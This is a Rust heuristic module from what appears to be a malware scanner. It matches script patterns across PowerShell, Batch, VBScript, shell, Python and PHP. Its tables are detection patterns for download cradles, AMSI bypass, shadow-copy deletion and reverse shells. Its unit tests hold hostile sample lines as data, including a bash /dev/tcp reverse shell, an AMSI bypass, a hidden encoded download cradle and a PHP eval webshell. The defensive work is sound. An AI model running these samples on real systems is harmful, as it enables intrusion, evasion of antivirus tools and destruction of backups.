//! Heuristik für Skripte (PowerShell, Batch, VBScript/JScript/HTA, Shell, Python, PHP/ASP/JSP).
//!
//! Jede Sprache hat eine Tabelle `(Muster, Schlüssel)`; die Regeln kombinieren Schlüssel.
//! Einzelne harmlose Befehle (z. B. `Invoke-WebRequest`) bleiben unter der Schwelle –
//! gefährlich wird erst die Kombination (Download **und** Ausführung, Verschleierung usw.).

use std::sync::OnceLock;

use super::Finding;
use super::util::{self, Hits, Table, obf_table};
use crate::filetype::ScriptLang;
use crate::types::Category;

const TEXT_LIMIT: usize = 4 * 1024 * 1024;

obf_table!(
    PS,
    [
        ("-encodedcommand", "enc"),
        ("-enc ", "enc"),
        ("-ec ", "enc"),
        ("frombase64string", "b64"),
        ("invoke-expression", "iex"),
        ("iex ", "iex"),
        ("iex(", "iex"),
        ("downloadstring", "dl"),
        ("downloadfile", "dl"),
        ("net.webclient", "dl"),
        ("invoke-webrequest", "dl"),
        ("start-bitstransfer", "dl"),
        ("invoke-restmethod", "dl"),
        ("iwr ", "dl"),
        ("-windowstyle hidden", "hidden"),
        ("-w hidden", "hidden"),
        ("-win hidden", "hidden"),
        ("-executionpolicy bypass", "bypass"),
        ("-ep bypass", "bypass"),
        ("-exec bypass", "bypass"),
        ("[reflection.assembly]::load", "reflect"),
        ("reflection.assembly]::load", "reflect"),
        ("assembly.load(", "reflect"),
        ("amsiinitfailed", "amsi"),
        ("amsiutils", "amsi"),
        ("amsicontext", "amsi"),
        ("amsiscanbuffer", "amsi"),
        ("set-mppreference", "defender"),
        ("add-mppreference", "defender"),
        ("disablerealtimemonitoring", "defender"),
        ("-exclusionpath", "defender"),
        ("virtualalloc", "valloc"),
        ("getdelegateforfunctionpointer", "delegate"),
        ("marshal]::copy", "marshal"),
        ("rtlmovememory", "marshal"),
        ("createthread", "createthread"),
        ("deflatestream", "compress"),
        ("gzipstream", "compress"),
        ("io.compression", "compress"),
        ("[char]", "char"),
        ("-bxor", "bxor"),
        ("invoke-mimikatz", "hacktool"),
        ("invoke-shellcode", "hacktool"),
        ("invoke-reflectivepeinjection", "hacktool"),
        ("sekurlsa::", "hacktool"),
        ("schtasks", "persist"),
        ("register-scheduledtask", "persist"),
        ("new-scheduledtask", "persist"),
        ("currentversion\\run", "persist"),
    ]
);

obf_table!(
    BAT,
    [
        ("vssadmin delete shadows", "shadow"),
        ("vssadmin.exe delete shadows", "shadow"),
        ("wmic shadowcopy delete", "shadow"),
        ("delete shadows /all", "shadow"),
        ("wbadmin delete", "shadow"),
        ("recoveryenabled no", "bcd_rec"),
        ("bootstatuspolicy ignoreallfailures", "bcd_rec"),
        ("wevtutil cl", "evtclear"),
        ("wevtutil.exe cl", "evtclear"),
        ("clear-eventlog", "evtclear"),
        ("certutil -urlcache", "certutil_dl"),
        ("certutil.exe -urlcache", "certutil_dl"),
        ("bitsadmin /transfer", "bits"),
        ("bitsadmin.exe /transfer", "bits"),
        ("reg add", "regadd"),
        ("\\currentversion\\run", "run_key"),
        ("schtasks /create", "schtask"),
        ("schtasks.exe /create", "schtask"),
        ("powershell", "ps"),
        (" -enc ", "enc"),
        ("-encodedcommand", "enc"),
        ("-windowstyle hidden", "hidden"),
        ("-w hidden", "hidden"),
        ("net user", "netuser"),
        (" /add", "add"),
        ("net localgroup administrators", "netadmin"),
        ("netsh advfirewall set", "fw"),
        ("state off", "off"),
        ("netsh firewall set opmode disable", "fw_off"),
        ("taskkill /f /im", "kill"),
        ("sc stop windefend", "av_name"),
        ("sc config windefend", "av_name"),
        ("msmpeng", "av_name"),
        ("mbam.exe", "av_name"),
        ("avp.exe", "av_name"),
        ("mshta", "mshta"),
        ("regsvr32 /s /n /u /i:http", "squiblydoo"),
        ("regsvr32 /s /u /i:http", "squiblydoo"),
        ("rundll32 javascript:", "rundll_js"),
        ("http://", "url"),
        ("https://", "url"),
        ("cipher /w", "cipher_wipe"),
    ]
);

obf_table!(
    VBS,
    [
        ("wscript.shell", "wshell"),
        ("shell.application", "wshell"),
        (".run(", "run"),
        (".run ", "run"),
        (".exec(", "run"),
        ("shellexecute", "run"),
        ("adodb.stream", "adodb"),
        ("msxml2.xmlhttp", "xhr"),
        ("microsoft.xmlhttp", "xhr"),
        ("winhttp.winhttprequest", "xhr"),
        ("msxml2.serverxmlhttp", "xhr"),
        ("savetofile", "savetofile"),
        ("eval(", "eval"),
        ("unescape(", "unescape"),
        ("fromcharcode", "fromcharcode"),
        ("chr(", "chr"),
        ("chrw(", "chr"),
        ("powershell", "ps"),
        ("cmd /c", "cmd"),
        ("cmd.exe", "cmd"),
        ("-encodedcommand", "enc"),
        ("-windowstyle hidden", "hidden"),
        (" -w hidden", "hidden"),
        ("winmgmts", "wmi"),
        ("win32_process", "wmi_proc"),
        ("regwrite", "regwrite"),
        ("\\currentversion\\run", "run_key"),
        ("mshta", "mshta"),
        ("document.write(unescape(", "docwrite_unescape"),
        ("function(p,a,c,k,e,d)", "packer"),
        ("function(p,a,c,k,e,r)", "packer"),
        ("http://", "url"),
        ("https://", "url"),
        ("window.moveto(-", "offscreen"),
        ("resizeto(0", "offscreen"),
    ]
);

obf_table!(
    SH,
    [
        ("| sh", "pipe_sh"),
        ("|sh", "pipe_sh"),
        ("| bash", "pipe_sh"),
        ("|bash", "pipe_sh"),
        ("| sudo bash", "pipe_sh"),
        ("| /bin/sh", "pipe_sh"),
        ("| /bin/bash", "pipe_sh"),
        ("curl ", "net"),
        ("wget ", "net"),
        ("base64 -d", "b64d"),
        ("base64 --decode", "b64d"),
        ("/dev/tcp/", "devtcp"),
        ("/dev/udp/", "devtcp"),
        ("bash -i", "interactive"),
        ("sh -i", "interactive"),
        ("nc -e", "nc_e"),
        ("ncat -e", "nc_e"),
        ("nc -c", "nc_e"),
        ("chmod +x", "chmodx"),
        ("chmod 777", "chmodx"),
        ("/tmp/", "tmp"),
        ("/dev/shm/", "tmp"),
        ("crontab", "cron"),
        ("/etc/cron", "cron"),
        ("authorized_keys", "authkeys"),
        ("ld.so.preload", "preload"),
        ("history -c", "histclear"),
        ("unset histfile", "histclear"),
        ("histfile=/dev/null", "histclear"),
        ("rm -rf /var/log", "logwipe"),
        ("shred ", "logwipe"),
        ("xmrig", "miner"),
        ("stratum+tcp", "miner"),
        ("minerd", "miner"),
    ]
);

obf_table!(
    PY,
    [
        ("exec(base64", "b64exec"),
        ("exec(__import__", "pyexec"),
        ("b64decode", "b64"),
        ("zlib.decompress", "zlib"),
        ("marshal.loads", "marshal"),
        ("exec(", "exec"),
        ("eval(", "exec"),
        ("socket.socket", "socket"),
        ("subprocess", "subprocess"),
        ("os.dup2", "dup2"),
        ("pty.spawn", "pty"),
        ("ctypes.windll.kernel32.virtualalloc", "valloc"),
        ("ctypes.cast", "ctypes"),
    ]
);

obf_table!(
    WEB,
    [
        ("eval(", "eval"),
        ("base64_decode(", "b64"),
        ("gzinflate(", "gz"),
        ("str_rot13(", "rot13"),
        ("assert(", "eval"),
        ("create_function(", "eval"),
        ("$_post", "input"),
        ("$_get", "input"),
        ("$_request", "input"),
        ("$_cookie", "input"),
        ("system(", "system"),
        ("shell_exec(", "system"),
        ("passthru(", "system"),
        ("popen(", "system"),
        ("proc_open(", "system"),
        ("chr(", "chr"),
        ("runtime.getruntime().exec", "jexec"),
        ("request.getparameter", "jinput"),
        ("eval(request", "aspeval"),
        ("execute(request", "aspeval"),
    ]
);

static T_PS: OnceLock<Table> = OnceLock::new();
static T_BAT: OnceLock<Table> = OnceLock::new();
static T_VBS: OnceLock<Table> = OnceLock::new();
static T_SH: OnceLock<Table> = OnceLock::new();
static T_PY: OnceLock<Table> = OnceLock::new();
static T_WEB: OnceLock<Table> = OnceLock::new();

fn push(out: &mut Vec<Finding>, id: &'static str, score: i32, msg: &str, cat: Category) {
    out.push(Finding::new(id, score, msg, Some(cat)));
}

pub fn analyze(lang: ScriptLang, data: &[u8], out: &mut Vec<Finding>) {
    let text = util::text_view(data, TEXT_LIMIT);
    let bytes = text.as_bytes();
    match lang {
        ScriptLang::PowerShell => powershell(util::cached(&T_PS, PS, false).scan(bytes), bytes, out),
        ScriptLang::Batch => batch(util::cached(&T_BAT, BAT, false).scan(bytes), out),
        ScriptLang::VbScript | ScriptLang::JScript | ScriptLang::Hta | ScriptLang::Wsf => {
            vbs(util::cached(&T_VBS, VBS, false).scan(bytes), bytes, out)
        }
        ScriptLang::Shell => shell(util::cached(&T_SH, SH, false).scan(bytes), out),
        ScriptLang::Python => python(util::cached(&T_PY, PY, false).scan(bytes), out),
        ScriptLang::Php | ScriptLang::WebScript => web(util::cached(&T_WEB, WEB, false).scan(bytes), bytes.len(), out),
        ScriptLang::Perl => {}
    }
}

fn blob_check(bytes: &[u8], out: &mut Vec<Finding>) {
    if util::longest_base64_run(bytes) >= 600 {
        push(out, "script.blob", 12, "Enthält sehr lange kodierte Datenblöcke", Category::Script);
    }
}

fn powershell(h: Hits, bytes: &[u8], out: &mut Vec<Finding>) {
    let (enc, b64, iex, dl) = (h.has("enc"), h.has("b64"), h.has("iex"), h.has("dl"));
    let (hidden, reflect, compress) = (h.has("hidden"), h.has("reflect"), h.has("compress"));

    if dl && iex {
        push(out, "ps.download_exec", 45, "Lädt Code aus dem Netz und führt ihn direkt aus (Download-Cradle)", Category::Downloader);
        if hidden || enc {
            push(out, "ps.stealth_cradle", 10, "…und versteckt bzw. verschlüsselt dabei die Ausführung", Category::Downloader);
        }
    } else if dl {
        push(out, "ps.download", 8, "Lädt Daten aus dem Netz", Category::Downloader);
    }
    if enc {
        push(out, "ps.encoded_command", 25, "Startet einen Base64-kodierten Befehl (-EncodedCommand)", Category::Script);
        if hidden {
            push(out, "ps.hidden_encoded", 15, "…und versteckt dabei das Fenster", Category::Script);
        }
    }
    if b64 && (iex || reflect) {
        push(out, "ps.b64_exec", 25, "Dekodiert Base64 und führt das Ergebnis aus", Category::Script);
        if compress {
            push(out, "ps.packed_payload", 15, "Die Nutzlast ist zusätzlich komprimiert (typisches Loader-Muster)", Category::Script);
        }
    }
    if h.has("amsi") {
        push(out, "ps.amsi_bypass", 45, "Manipuliert AMSI, um Virenscanner zu umgehen", Category::Trojan);
    }
    if h.has("defender") {
        push(out, "ps.defender_tamper", 35, "Ändert Einstellungen von Windows Defender (Ausnahmen/Echtzeitschutz)", Category::Trojan);
    }
    if h.has("valloc") && (h.has("marshal") || h.has("delegate") || h.has("createthread")) {
        push(out, "ps.shellcode_loader", 45, "Lädt Maschinencode in den Speicher und führt ihn aus (Shellcode-Loader)", Category::Trojan);
    }
    if hidden && h.has("bypass") {
        push(out, "ps.hidden_bypass", 15, "Läuft versteckt und umgeht die Ausführungsrichtlinie", Category::Script);
    }
    if h.has("hacktool") {
        push(out, "ps.hacktool", 50, "Enthält Befehle bekannter Angriffs-Frameworks (Credential-Dumper, Shellcode-Injektoren)", Category::HackTool);
    }
    if h.has("persist") && (hidden || enc) {
        push(out, "ps.persistence", 15, "Richtet versteckt einen Autostart/eine geplante Aufgabe ein", Category::Script);
    }
    if util::dense(h.count("char"), bytes.len(), 25, 1.0) || h.count("bxor") >= 5 {
        push(out, "ps.obfuscated", 15, "Stark verschleierter Code (Zeichenkonstruktion/XOR)", Category::Script);
    }
    blob_check(bytes, out);
}

fn batch(h: Hits, out: &mut Vec<Finding>) {
    if h.has("shadow") {
        push(out, "bat.shadow_delete", 40, "Löscht Schattenkopien (typisch für Ransomware)", Category::Ransomware);
    }
    if h.has("bcd_rec") {
        push(out, "bat.recovery_off", 25, "Deaktiviert die Windows-Wiederherstellung", Category::Ransomware);
        if h.has("shadow") {
            push(
                out,
                "bat.ransomware_prep",
                25,
                "Löscht Schattenkopien und deaktiviert die Wiederherstellung – klassische Ransomware-Vorbereitung",
                Category::Ransomware,
            );
        }
    }
    if h.has("evtclear") {
        push(out, "bat.log_clear", 20, "Löscht Ereignisprotokolle", Category::Script);
    }
    if h.has("certutil_dl") {
        push(out, "bat.certutil_download", 30, "Lädt Dateien über certutil herunter", Category::Downloader);
    }
    if h.has("bits") && h.has("url") {
        push(out, "bat.bits_download", 20, "Lädt Dateien über BITS herunter", Category::Downloader);
    }
    if h.has("ps") && (h.has("enc") || h.has("hidden")) {
        push(out, "bat.powershell_stealth", 25, "Startet PowerShell verschlüsselt oder versteckt", Category::Script);
    }
    if h.has("netuser") && h.has("add") {
        push(out, "bat.add_user", 20, "Legt ein Benutzerkonto an", Category::Script);
        if h.has("netadmin") {
            push(out, "bat.add_admin", 15, "…und nimmt es in die Administratorgruppe auf", Category::Backdoor);
        }
    }
    if h.has("fw_off") || (h.has("fw") && h.has("off")) {
        push(out, "bat.firewall_off", 20, "Schaltet die Windows-Firewall ab", Category::Script);
    }
    if h.has("av_name") && (h.has("kill") || h.has("av_name")) && (h.has("kill") || h.count("av_name") >= 2) {
        push(out, "bat.kill_av", 30, "Beendet oder deaktiviert Sicherheitssoftware", Category::Trojan);
    }
    if h.has("schtask") && (h.has("ps") || h.has("mshta") || h.has("url")) {
        push(out, "bat.persistence", 20, "Richtet eine geplante Aufgabe für Nachladecode ein", Category::Script);
    }
    if h.has("regadd") && h.has("run_key") {
        push(out, "bat.autostart", 12, "Schreibt einen Autostart-Eintrag", Category::Script);
    }
    if h.has("squiblydoo") || h.has("rundll_js") {
        push(out, "bat.lolbin_script", 40, "Führt entfernte Skripte über regsvr32/rundll32 aus", Category::Trojan);
    }
    if h.has("mshta") && h.has("url") {
        push(out, "bat.mshta_remote", 30, "Startet eine entfernte HTA-Datei über mshta", Category::Downloader);
    }
    if h.has("cipher_wipe") {
        push(out, "bat.wipe_free_space", 10, "Überschreibt freien Speicherplatz (cipher /w)", Category::Script);
    }
}

fn vbs(h: Hits, bytes: &[u8], out: &mut Vec<Finding>) {
    let launches = h.has("run") || h.has("wshell");
    // Große Dateien sind fast immer legitime Bibliotheken/Bundles, keine Dropper.
    let small = bytes.len() < 400_000;
    if h.has("xhr") && h.has("adodb") && h.has("savetofile") {
        push(out, "vbs.downloader", 40, "Lädt Dateien herunter und speichert sie (XMLHTTP + ADODB.Stream)", Category::Downloader);
        if launches {
            push(out, "vbs.download_exec", 15, "…und startet sie anschließend", Category::Downloader);
        }
    }
    if h.has("wshell") && (h.has("ps") || h.has("cmd")) && h.has("run") {
        push(out, "vbs.shell_exec", 20, "Startet Shell- bzw. PowerShell-Befehle", Category::Script);
        if h.has("enc") || h.has("hidden") {
            push(out, "vbs.stealth_powershell", 15, "…verschlüsselt oder versteckt", Category::Script);
        }
    }
    if small && h.has("eval") && (h.has("unescape") || h.has("fromcharcode") || h.has("packer")) {
        push(out, "js.obfuscated_eval", 30, "Führt dynamisch entschlüsselten Code aus (eval + unescape/fromCharCode/Packer)", Category::Script);
    }
    if util::dense(h.count("fromcharcode"), bytes.len(), 20, 0.5) || util::dense(h.count("chr"), bytes.len(), 40, 2.0) {
        push(out, "vbs.obfuscated", 20, "Baut Zeichenketten massenhaft aus Zeichencodes zusammen (Verschleierung)", Category::Script);
    }
    if h.has("wmi") && h.has("wmi_proc") {
        push(out, "vbs.wmi_process", 20, "Startet Prozesse über WMI", Category::Script);
    }
    if h.has("regwrite") && h.has("run_key") {
        push(out, "vbs.autostart", 15, "Schreibt einen Autostart-Eintrag", Category::Script);
    }
    if h.has("mshta") && h.has("url") {
        push(out, "vbs.mshta_remote", 20, "Startet entfernte HTA-Inhalte", Category::Downloader);
    }
    if h.has("docwrite_unescape") {
        push(out, "js.document_write_unescape", 25, "Schreibt entschlüsselten Code in die Seite", Category::Script);
    }
    if h.has("offscreen") && launches {
        push(out, "vbs.hidden_window", 15, "Versteckt das eigene Fenster und startet Programme", Category::Script);
    }
    if small {
        blob_check(bytes, out);
    }
}

fn shell(h: Hits, out: &mut Vec<Finding>) {
    let net = h.has("net");
    if net && h.has("pipe_sh") {
        push(out, "sh.pipe_to_shell", 25, "Führt aus dem Netz geladenen Code direkt in der Shell aus", Category::Downloader);
    }
    if h.has("b64d") && h.has("pipe_sh") {
        push(out, "sh.b64_exec", 35, "Dekodiert Base64 und führt es in der Shell aus", Category::Script);
    }
    if h.has("devtcp") && h.has("interactive") {
        push(out, "sh.reverse_shell", 50, "Öffnet eine Reverse-Shell (/dev/tcp)", Category::Backdoor);
    }
    if h.has("nc_e") {
        push(out, "sh.netcat_shell", 45, "Öffnet eine Shell über netcat (-e)", Category::Backdoor);
    }
    if net && h.has("chmodx") && h.has("tmp") {
        push(out, "sh.dropper", 30, "Lädt eine Datei nach /tmp, macht sie ausführbar und startet sie", Category::Dropper);
    }
    if h.has("cron") && net {
        push(out, "sh.cron_persistence", 20, "Richtet einen Cron-Job für Nachladecode ein", Category::Script);
    }
    if h.has("preload") {
        push(out, "sh.ld_preload", 35, "Verändert /etc/ld.so.preload (Rootkit-Technik)", Category::Backdoor);
    }
    match (h.has("histclear"), h.has("logwipe")) {
        (true, true) => push(out, "sh.anti_forensics", 25, "Löscht Verlauf und Protokolle", Category::Script),
        (true, false) | (false, true) => push(out, "sh.anti_forensics", 10, "Verwischt Spuren (Verlauf/Protokolle)", Category::Script),
        _ => {}
    }
    if h.has("miner") {
        let score = if h.0.get("miner").copied().unwrap_or(0) >= 2 { 50 } else { 20 };
        push(out, "sh.miner", score, "Verweist auf Kryptominer", Category::Miner);
    }
}

fn python(h: Hits, out: &mut Vec<Finding>) {
    if (h.has("b64exec") || h.has("pyexec") || h.has("exec")) && h.has("b64") && (h.has("zlib") || h.has("marshal")) {
        push(out, "py.packed_exec", 45, "Entpackt Code (Base64/zlib/marshal) und führt ihn aus", Category::Script);
    } else if h.has("b64exec") {
        push(out, "py.b64_exec", 35, "Führt Base64-kodierten Code aus", Category::Script);
    }
    if h.has("socket") && h.has("dup2") && (h.has("subprocess") || h.has("pty")) {
        push(out, "py.reverse_shell", 45, "Leitet eine Shell über einen Socket um (Reverse-Shell)", Category::Backdoor);
    }
    if h.has("valloc") && h.has("ctypes") {
        push(out, "py.shellcode_loader", 40, "Lädt Maschinencode per ctypes in den Speicher", Category::Trojan);
    }
}

fn web(h: Hits, len: usize, out: &mut Vec<Finding>) {
    let input = h.has("input");
    if h.has("eval") && input {
        push(out, "php.eval_input", 45, "Führt Eingaben des Besuchers als Code aus (eval auf $_POST/$_GET)", Category::Webshell);
    }
    if h.has("system") && input {
        push(out, "php.exec_input", 40, "Führt Eingaben des Besuchers als Systembefehl aus", Category::Webshell);
    }
    if h.has("eval") && h.has("b64") && (h.has("gz") || h.has("rot13")) {
        push(out, "php.packed", 35, "Entpackt verschleierten Code und führt ihn aus", Category::Webshell);
    }
    if util::dense(h.count("chr"), len, 40, 2.0) {
        push(out, "php.obfuscated", 20, "Baut Code aus Zeichencodes zusammen (Verschleierung)", Category::Webshell);
    }
    if h.has("jexec") && h.has("jinput") {
        push(out, "php.jsp_exec", 45, "Führt Systembefehle aus Anfrageparametern aus (JSP-Webshell)", Category::Webshell);
    }
    if h.has("aspeval") {
        push(out, "php.asp_eval", 45, "Führt Anfrageparameter als Code aus (ASP-Webshell)", Category::Webshell);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::heuristics::util::obf_str;

    fn run(lang: ScriptLang, text: &str) -> (i32, Vec<&'static str>) {
        let mut out = Vec::new();
        analyze(lang, text.as_bytes(), &mut out);
        (out.iter().map(|f| f.score).sum(), out.iter().map(|f| f.id).collect())
    }

    #[test]
    fn powershell_cradle_and_encoded() {
        let (score, ids) = run(
            ScriptLang::PowerShell,
            &obf_str!("powershell -NoP -W Hidden -EncodedCommand SQBFAFgA\nIEX (New-Object Net.WebClient).DownloadString('http://x.test/a')"),
        );
        assert!(ids.contains(&"ps.download_exec") && ids.contains(&"ps.encoded_command"), "{ids:?}");
        assert!(score >= 90, "{score}");
    }

    #[test]
    fn harmless_powershell_stays_clean() {
        let (score, _) = run(
            ScriptLang::PowerShell,
            "Get-ChildItem C:\\Temp | Where-Object { $_.Length -gt 1MB }\nInvoke-WebRequest https://example.org/file.zip -OutFile a.zip\n",
        );
        assert!(score < 20, "{score}");
    }

    #[test]
    fn amsi_bypass() {
        let (_, ids) = run(
            ScriptLang::PowerShell,
            &obf_str!(
                "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"
            ),
        );
        assert!(ids.contains(&"ps.amsi_bypass"));
    }

    #[test]
    fn batch_ransomware_prep() {
        let (score, ids) = run(
            ScriptLang::Batch,
            &obf_str!("@echo off\nvssadmin delete shadows /all /quiet\nbcdedit /set {default} recoveryenabled No\nwevtutil cl System\n"),
        );
        assert!(ids.contains(&"bat.shadow_delete") && ids.contains(&"bat.recovery_off"));
        assert!(score >= 80);
        let (clean, _) = run(ScriptLang::Batch, "@echo off\necho Hallo\ncopy a.txt b.txt\n");
        assert_eq!(clean, 0);
    }

    #[test]
    fn vbs_downloader() {
        let (score, ids) = run(
            ScriptLang::VbScript,
            &obf_str!(
                "Set x = CreateObject(\"MSXML2.XMLHTTP\")\nx.Open \"GET\", \"http://a.test/p\"\nSet s = CreateObject(\"ADODB.Stream\")\ns.SaveToFile \"p.exe\"\nSet w = CreateObject(\"WScript.Shell\")\nw.Run \"p.exe\""
            ),
        );
        assert!(ids.contains(&"vbs.downloader") && ids.contains(&"vbs.download_exec"), "{ids:?}");
        assert!(score >= 55);
    }

    #[test]
    fn shell_reverse_shell_and_clean() {
        let (_, ids) = run(ScriptLang::Shell, &obf_str!("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"));
        assert!(ids.contains(&"sh.reverse_shell"));
        let (score, _) = run(ScriptLang::Shell, "#!/bin/sh\nset -e\nmake && make install\n");
        assert_eq!(score, 0);
    }

    #[test]
    fn php_webshell() {
        let (_, ids) = run(ScriptLang::Php, &obf_str!("<?php eval($_POST['cmd']); ?>"));
        assert!(ids.contains(&"php.eval_input"));
    }
}
